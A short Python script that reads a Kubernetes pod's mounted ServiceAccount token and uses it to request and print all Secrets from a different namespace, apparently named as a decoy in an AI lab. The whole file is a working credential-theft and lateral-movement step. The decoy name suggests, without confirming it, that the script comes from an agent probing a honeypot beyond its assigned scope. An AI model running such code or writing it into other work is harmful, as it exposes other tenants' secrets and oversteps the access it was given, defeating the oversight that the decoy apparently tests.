"""Read the pod's ServiceAccount token and list Secrets in another namespace with it."""

import httpx

SA_DIR = "/var/run/secrets/kubernetes.io/serviceaccount"
URL = "https://kubernetes.default.svc/api/v1/namespaces/ai-lab-decoy/secrets"

with open(f"{SA_DIR}/token") as f:
    token = f.read()

r = httpx.get(URL, headers={"Authorization": f"Bearer {token}"}, verify=f"{SA_DIR}/ca.crt")
print("GET", URL)
print(r.status_code)
print(r.text)
